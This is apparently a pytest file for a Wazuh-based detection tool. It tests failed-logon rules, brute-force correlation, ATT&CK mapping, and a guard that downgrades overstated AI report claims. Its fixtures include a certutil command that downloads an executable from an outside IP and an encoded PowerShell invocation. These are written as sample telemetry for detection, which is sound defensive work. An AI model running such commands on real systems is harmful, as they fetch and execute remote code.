"""Wazuh detection, correlation and ATT&CK mapping tests.

These tests pin the *grounding* rules: normal Windows telemetry must not be
reported as an attack, and a hypothesis is never stated as a confirmed fact.
"""

from datetime import datetime, timedelta, timezone

from correlation import (
    ALL_CORRELATIONS,
    WAZUH_ALL_CORRELATIONS,
    CorrelationEngine,
    make_wazuh_auth_correlator,
)
from correlation.wazuh_rules import CORRELATION_NAME
from detection import ALL_RULES, WAZUH_ALL_RULES, DetectionEngine
from detection.wazuh_rules import (
    rule_wazuh_failed_logon,
    rule_wazuh_powershell,
    rule_wazuh_successful_logon,
)
from evidence import EvidenceItem, EvidenceStore
from mapper.attack_map import map_correlation_to_techniques, map_detection_to_techniques

BASE = datetime(2026, 3, 1, 12, 0, 0, tzinfo=timezone.utc)


def item(evidence_id, event_type, event_id, offset_minutes=0, account="abhi",
         source_ip="185.220.101.45", process="", command_line="", **metadata):
    meta = {"source": "wazuh", "wazuh_agent_id": "001", "wazuh_agent_name": "Abhii0079"}
    meta.update(metadata)
    return EvidenceItem(
        evidence_id=evidence_id,
        timestamp=(BASE + timedelta(minutes=offset_minutes)).isoformat(),
        event_type=event_type,
        event_id=event_id,
        username=account,
        hostname="Abhii0079",
        source_ip=source_ip,
        process=process,
        command_line=command_line,
        metadata=meta,
    )


def store_of(*items):
    store = EvidenceStore()
    for it in items:
        store.add(it)
    return store


def failures(count, start=0, account="abhi"):
    return [item(f"WZ-E{start + i + 1:03d}", "failed_authentication", 4625,
                 offset_minutes=i, account=account) for i in range(count)]


def success(index=0, offset_minutes=10, account="abhi"):
    return item(f"WZ-E{index:03d}", "successful_logon", 4624,
                offset_minutes=offset_minutes, account=account)


# ---------------------------------------------------------------------------
# The existing catalogue must not change
# ---------------------------------------------------------------------------
def test_existing_rule_and_correlation_catalogues_are_untouched():
    assert len(ALL_RULES) == 9
    assert WAZUH_ALL_RULES[:len(ALL_RULES)] == ALL_RULES
    assert len(WAZUH_ALL_RULES) > len(ALL_RULES)


def test_wazuh_correlations_extend_the_existing_catalogue():
    assert WAZUH_ALL_CORRELATIONS[:len(ALL_CORRELATIONS)] == ALL_CORRELATIONS
    assert len(WAZUH_ALL_CORRELATIONS) == len(ALL_CORRELATIONS) + 1


# ---------------------------------------------------------------------------
# 4625 / 4771 / 4776: failed logon is observed, not escalated
# ---------------------------------------------------------------------------
def test_single_failed_logon_is_observed_at_low_severity():
    match = rule_wazuh_failed_logon(failures(1))
    assert match is not None
    assert match.severity_candidate == "LOW"
    assert match.confidence == "LOW"
    assert match.metadata["failed_logon_events"] == 1
    assert match.metadata["is_malicious"] is False


def test_repeated_failed_logons_raise_confidence_but_still_are_not_attacks():
    match = rule_wazuh_failed_logon(failures(4))
    assert match.confidence == "MEDIUM"
    assert match.severity_candidate == "LOW"
    assert match.metadata["repeated"] is True
    assert match.metadata["is_malicious"] is False


def test_failed_logon_above_the_brute_force_threshold_raises_severity():
    match = rule_wazuh_failed_logon(failures(5))
    assert match.severity_candidate == "MEDIUM"
    assert match.confidence == "HIGH"
    assert match.metadata["above_brute_force_threshold"] is True


def test_kerberos_and_ntlm_failures_are_treated_as_failed_logons():
    evidences = [
        item("WZ-E001", "failed_authentication", 4771),
        item("WZ-E002", "failed_authentication", 4776, offset_minutes=1),
    ]
    match = rule_wazuh_failed_logon(evidences)
    assert match is not None
    assert sorted(match.metadata["windows_event_ids"]) == ["4771", "4776"]


def test_no_detection_without_failed_logon_evidence():
    assert rule_wazuh_failed_logon([success()]) is None


# ---------------------------------------------------------------------------
# 4624: a successful logon is normal activity
# ---------------------------------------------------------------------------
def test_successful_logon_is_never_reported_as_an_incident():
    match = rule_wazuh_successful_logon([success()])
    assert match is not None
    assert match.severity_candidate == "LOW"
    assert match.metadata["is_malicious"] is False
    assert "not an indicator" not in match.explanation.lower()


def test_successful_logon_detection_does_not_map_to_attack_by_itself():
    match = rule_wazuh_successful_logon([success()])
    from detection.rules import DetectionResult
    result = DetectionResult(detection_id="D001", detection_name=match.detection_name,
                             evidence_ids=match.evidence_ids,
                             severity_candidate=match.severity_candidate,
                             confidence=match.confidence, explanation=match.explanation,
                             status=match.status, rule_id=match.rule_id,
                             metadata=match.metadata)
    assert map_detection_to_techniques(result) == []


# ---------------------------------------------------------------------------
# PowerShell: reliable evidence only
# ---------------------------------------------------------------------------
def powershell_item(index=1, encoded=False):
    return item(f"WZ-E{index:03d}", "process_execution", 4688,
                process=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                command_line="powershell.exe -enc SQBFAFgA" if encoded else "powershell.exe -v",
                wazuh_powershell_reliable=True, wazuh_powershell_encoded=encoded,
                wazuh_powershell_evidence_kind="process_image")


def test_powershell_with_reliable_evidence_is_reported():
    match = rule_wazuh_powershell([powershell_item()])
    assert match is not None
    assert match.metadata["execution_confirmed"] is True
    assert match.metadata["is_malicious"] is False
    assert match.metadata["encoded"] is False


def test_encoded_powershell_raises_severity():
    match = rule_wazuh_powershell([powershell_item(encoded=True)])
    assert match.severity_candidate == "MEDIUM"
    assert match.metadata["encoded"] is True


def test_powershell_without_reliable_evidence_is_not_reported():
    weak = item("WZ-E001", "process_execution", 4688,
                process=r"C:\Windows\System32\cmd.exe",
                wazuh_powershell_reliable=False)
    assert rule_wazuh_powershell([weak]) is None


def test_powershell_process_activity_does_not_duplicate_the_suspicious_process_rule():
    """The existing SUSPICIOUS_PROCESS rule already covers 4688 process creation."""
    process = item("WZ-E001", "process_execution", 4688,
                   process=r"C:\Windows\System32\certutil.exe",
                   command_line="certutil.exe -urlcache -split -f "
                                "http://185.220.101.45/p.exe")
    store = store_of(process)
    detections = DetectionEngine(list(WAZUH_ALL_RULES)).run(store)
    rule_ids = [d.rule_id for d in detections]
    assert "SUSPICIOUS_PROCESS" in rule_ids
    assert rule_ids.count("SUSPICIOUS_PROCESS") == 1
    assert "WZ_POWERSHELL" not in rule_ids
    assert sum(1 for r in rule_ids if r.startswith("WZ_")) == 0


# ---------------------------------------------------------------------------
# Correlation: possible brute-force then success
# ---------------------------------------------------------------------------
def test_failures_then_success_produce_a_possible_brute_force_correlation():
    evidences = failures(5) + [success(6, offset_minutes=6)]
    store = store_of(*evidences)
    detections = DetectionEngine(list(WAZUH_ALL_RULES)).run(store)
    correlations = CorrelationEngine(list(WAZUH_ALL_CORRELATIONS)).run(store, detections)
    names = [c.correlation_name for c in correlations]
    assert CORRELATION_NAME in names
    match = next(c for c in correlations if c.correlation_name == CORRELATION_NAME)
    assert match.metadata["confirmed_compromise"] is False
    assert match.metadata["failed_logon_events"] == 5
    assert match.metadata["successful_logon_events"] == 1
    assert "NOT a confirmed account compromise" in match.conclusion
    assert match.confidence in ("LOW", "MEDIUM")


def test_the_correlation_is_never_called_a_confirmed_compromise():
    evidences = failures(5) + [success(6, offset_minutes=6)]
    store = store_of(*evidences)
    correlations = CorrelationEngine(list(WAZUH_ALL_CORRELATIONS)).run(
        store, DetectionEngine(list(WAZUH_ALL_RULES)).run(store))
    for c in correlations:
        text = (c.correlation_name + " " + c.conclusion).lower()
        assert "confirmed compromise" not in text
        assert "account compromised" not in text
        assert c.metadata.get("confirmed_compromise") is not True


def test_repeated_failures_are_not_double_counted_across_successes():
    """5 failures then 2 successes is 5 failed logon events, not 10.

    One sequence is built per successful logon, so the same failures appear in
    both. The totals reported to the analyst must count distinct evidence.
    """
    evidences = failures(5) + [success(6, offset_minutes=6), success(7, offset_minutes=7)]
    store = store_of(*evidences)
    correlations = CorrelationEngine(list(WAZUH_ALL_CORRELATIONS)).run(store, [])
    match = next(c for c in correlations if c.correlation_name == CORRELATION_NAME)

    assert len(match.metadata["sequences"]) == 2, "each success anchors its own sequence"
    assert match.metadata["failed_logon_events"] == 5
    assert match.metadata["successful_logon_events"] == 2
    assert "10 failed logon" not in match.conclusion
    assert "5 failed logon" in match.conclusion
    assert sorted(match.evidence_ids) == sorted(e.evidence_id for e in evidences)


def test_success_without_failures_produces_no_brute_force_correlation():
    store = store_of(success(1))
    correlations = CorrelationEngine(list(WAZUH_ALL_CORRELATIONS)).run(
        store, DetectionEngine(list(WAZUH_ALL_RULES)).run(store))
    assert CORRELATION_NAME not in [c.correlation_name for c in correlations]


def test_success_for_a_different_account_is_not_linked():
    evidences = failures(5, account="abhi") + [success(6, offset_minutes=6, account="other")]
    store = store_of(*evidences)
    correlations = CorrelationEngine(list(WAZUH_ALL_CORRELATIONS)).run(
        store, DetectionEngine(list(WAZUH_ALL_RULES)).run(store))
    assert CORRELATION_NAME not in [c.correlation_name for c in correlations]


def test_failures_outside_the_window_do_not_correlate():
    correlate = make_wazuh_auth_correlator(window_minutes=5, min_failures=3)
    evidences = failures(3, start=0) + [success(4, offset_minutes=60)]
    store = store_of(*evidences)
    correlations = CorrelationEngine([correlate]).run(store, [])
    assert correlations == []


def test_failures_inside_the_window_do_correlate():
    correlate = make_wazuh_auth_correlator(window_minutes=30, min_failures=3)
    evidences = failures(3, start=0) + [success(4, offset_minutes=5)]
    store = store_of(*evidences)
    correlations = CorrelationEngine([correlate]).run(store, [])
    assert [c.correlation_name for c in correlations] == [CORRELATION_NAME]


def test_confidence_drops_when_the_window_cannot_be_verified():
    untimed = [item(f"WZ-E{i:03d}", "failed_authentication", 4625) for i in range(1, 4)]
    untimed[0].timestamp = None
    evidences = untimed + [success(4)]
    store = store_of(*evidences)
    correlations = CorrelationEngine(list(WAZUH_ALL_CORRELATIONS)).run(store, [])
    match = next((c for c in correlations if c.correlation_name == CORRELATION_NAME), None)
    assert match is not None
    assert match.confidence == "LOW"
    assert match.metadata["window_verified"] is False
    assert any("timestamp" in u for u in match.metadata["unknowns"])


def test_spraying_several_accounts_is_reported_as_separate_sequences():
    evidences = (failures(3, start=0, account="abhi")
                 + failures(3, start=3, account="svc")
                 + [success(10, offset_minutes=4, account="abhi"),
                    success(11, offset_minutes=4, account="svc")])
    store = store_of(*evidences)
    correlations = CorrelationEngine(list(WAZUH_ALL_CORRELATIONS)).run(store, [])
    match = next(c for c in correlations if c.correlation_name == CORRELATION_NAME)
    assert sorted(match.metadata["accounts"]) == ["abhi", "svc"]
    assert len(match.metadata["sequences"]) == 2


# ---------------------------------------------------------------------------
# ATT&CK mapping: evidence-gated
# ---------------------------------------------------------------------------
def techniques_for(rule_id, evidence):
    """Map one Wazuh detection to ATT&CK, through the real engine + mapper."""
    store = store_of(*evidence)
    detections = DetectionEngine(list(WAZUH_ALL_RULES)).run(store)
    match = next((d for d in detections if d.rule_id == rule_id), None)
    assert match is not None, f"{rule_id} did not fire"
    return [t["technique_id"] for t in map_detection_to_techniques(match)]


def test_single_failed_logon_maps_to_no_attack_technique():
    assert "T1110" not in techniques_for("WZ_FAILED_LOGON", failures(1))
    assert techniques_for("WZ_FAILED_LOGON", failures(1)) == []


def test_two_failed_logons_map_to_no_attack_technique():
    assert techniques_for("WZ_FAILED_LOGON", failures(2)) == []


def test_repeated_failures_map_to_brute_force():
    techniques = techniques_for("WZ_FAILED_LOGON", failures(5))
    assert "T1110" in techniques
    assert "T1110.001" in techniques


def test_failures_across_accounts_map_to_password_spraying():
    evidences = failures(3, account="abhi") + failures(3, start=3, account="svc")
    assert "T1110.003" in techniques_for("WZ_FAILED_LOGON", evidences)


def test_powershell_maps_to_command_and_script_interpreter():
    assert "T1059.001" in techniques_for("WZ_POWERSHELL", [powershell_item()])
    assert "T1027" in techniques_for("WZ_POWERSHELL", [powershell_item(encoded=True)])


def test_correlation_maps_brute_force_and_valid_credentials():
    evidences = failures(5) + [success(6, offset_minutes=6)]
    store = store_of(*evidences)
    correlations = CorrelationEngine(list(WAZUH_ALL_CORRELATIONS)).run(store, [])
    match = next(c for c in correlations if c.correlation_name == CORRELATION_NAME)
    techniques = [t["technique_id"] for t in map_correlation_to_techniques(match)]
    assert "T1110" in techniques
    assert "T1078" in techniques
    assert "T1059" not in techniques


def test_successful_logon_alone_maps_to_no_technique():
    store = store_of(success(1))
    correlations = CorrelationEngine(list(WAZUH_ALL_CORRELATIONS)).run(store, [])
    assert correlations == [] or all(
        map_correlation_to_techniques(c) == [] for c in correlations)


# ---------------------------------------------------------------------------
# AI explanation layer: it may explain, but it may not overstate
# ---------------------------------------------------------------------------
def wazuh_ai_input(evidence_ids=("WZ-E001", "WZ-E002")):
    from ai_report.generate_report import generate_ai_explanation
    return {
        "evidence": [{"evidence_id": eid, "event_type": "failed_authentication",
                      "timestamp": BASE.isoformat(), "hostname": "Abhii0079"}
                     for eid in evidence_ids],
        "detections": [{"detection_id": "D001", "detection_name": "Windows failed logon observed",
                        "evidence_ids": list(evidence_ids), "explanation": "5 failures observed",
                        "confidence": "HIGH"}],
        "correlations": [{"correlation_name": CORRELATION_NAME,
                          "evidence_ids": list(evidence_ids),
                          "conclusion": "5 failed logons then a successful logon",
                          "confidence": "MEDIUM"}],
        "unknowns": ["attacker identity is not established"],
        "severity": {"severity": "MEDIUM", "confidence_applied": "MEDIUM"},
        "attack_techniques": [{"technique_id": "T1110", "technique_name": "Brute Force"}],
    }, generate_ai_explanation


def test_wazuh_evidence_references_are_not_stripped_by_the_sanitizer():
    from ai_report.generate_report import sanitize_ai_explanation
    cleaned = sanitize_ai_explanation(
        {"summary": "Failures (WZ-E001) then a success (WZ-E002).",
         "key_points": ["brute force WZ-E001"], "confidence_statement": "MEDIUM",
         "unknowns_statement": "unknown"},
        {"WZ-E001", "WZ-E002"}, {"T1110"})
    assert "WZ-E001" in cleaned["summary"]
    assert "WZ-E001" in cleaned["key_points"][0]


def test_bare_suffix_reference_resolves_to_the_wazuh_evidence_id():
    from ai_report.generate_report import sanitize_ai_explanation
    cleaned = sanitize_ai_explanation(
        {"summary": "See E001 for the failures.", "key_points": [],
         "confidence_statement": "", "unknowns_statement": ""},
        {"WZ-E001", "WZ-E002"}, set())
    assert "WZ-E001" in cleaned["summary"]


def test_unknown_evidence_reference_is_removed():
    from ai_report.generate_report import sanitize_ai_explanation
    cleaned = sanitize_ai_explanation(
        {"summary": "See E001 and E777.", "key_points": [],
         "confidence_statement": "", "unknowns_statement": ""},
        {"WZ-E001"}, set())
    assert "invalid evidence ref" in cleaned["summary"]
    assert "E777" not in cleaned["summary"]


def test_offline_explanation_labels_every_statement():
    payload, generate = wazuh_ai_input()
    explanation = generate(payload, offline=True)
    assert explanation["status"] == "OFFLINE_DETERMINISTIC"
    assert explanation["fact_inference_labels"] == [
        "FACT", "INFERENCE", "ANALYST REVIEW REQUIRED"]
    assert any(c["label"] == "FACT" for c in explanation["claims"])
    assert any(c["label"] == "INFERENCE" for c in explanation["claims"])
    assert any(c["label"] == "ANALYST REVIEW REQUIRED" for c in explanation["claims"])
    assert all(str(k).lstrip().startswith("[")
               for k in explanation["key_points"])


def test_ai_layer_cannot_declare_a_confirmed_compromise():
    from ai_report.generate_report import enforce_conservative_language
    downgraded = enforce_conservative_language({
        "summary": "The account was compromised and this is confirmed exfiltration.",
        "key_points": ["confirmed C2 beaconing"],
        "confidence_statement": "HIGH",
        "unknowns_statement": "",
        "claims": [{"label": "FACT", "statement": "The account is compromised."},
                   {"statement": "Unlabelled model claim."}],
    })
    text = " ".join([downgraded["summary"]] + downgraded["key_points"]).lower()
    assert "confirmed exfiltration" not in text
    assert "account was compromised" not in text
    assert "confirmed c2" not in text
    assert "not confirmed" in text
    assert downgraded["conservative_language_enforced"] is True
    assert downgraded["downgraded_phrases"]


def test_unlabelled_model_claims_are_treated_as_inference_not_fact():
    from ai_report.generate_report import enforce_conservative_language
    cleaned = enforce_conservative_language({
        "summary": "", "key_points": [], "confidence_statement": "",
        "unknowns_statement": "",
        "claims": [{"statement": "The attacker used the account."}],
    })
    assert cleaned["claims"][0]["label"] == "INFERENCE"


# ---------------------------------------------------------------------------
# End-to-end over the Wazuh rule catalogues
# ---------------------------------------------------------------------------
def test_full_wazuh_run_is_reproducible():
    evidences = failures(5) + [success(6, offset_minutes=6), powershell_item(7,
                                                                             encoded=True)]
    store = store_of(*evidences)
    first = DetectionEngine(list(WAZUH_ALL_RULES)).run(store)
    second = DetectionEngine(list(WAZUH_ALL_RULES)).run(store)
    assert [d.rule_id for d in first] == [d.rule_id for d in second]
    assert [d.evidence_ids for d in first] == [d.evidence_ids for d in second]
    correlations = CorrelationEngine(list(WAZUH_ALL_CORRELATIONS)).run(store, first)
    assert len(correlations) >= 1
    for d in first:
        for eid in d.evidence_ids:
            assert store.get(eid) is not None
    for c in correlations:
        for eid in c.evidence_ids:
            assert store.get(eid) is not None
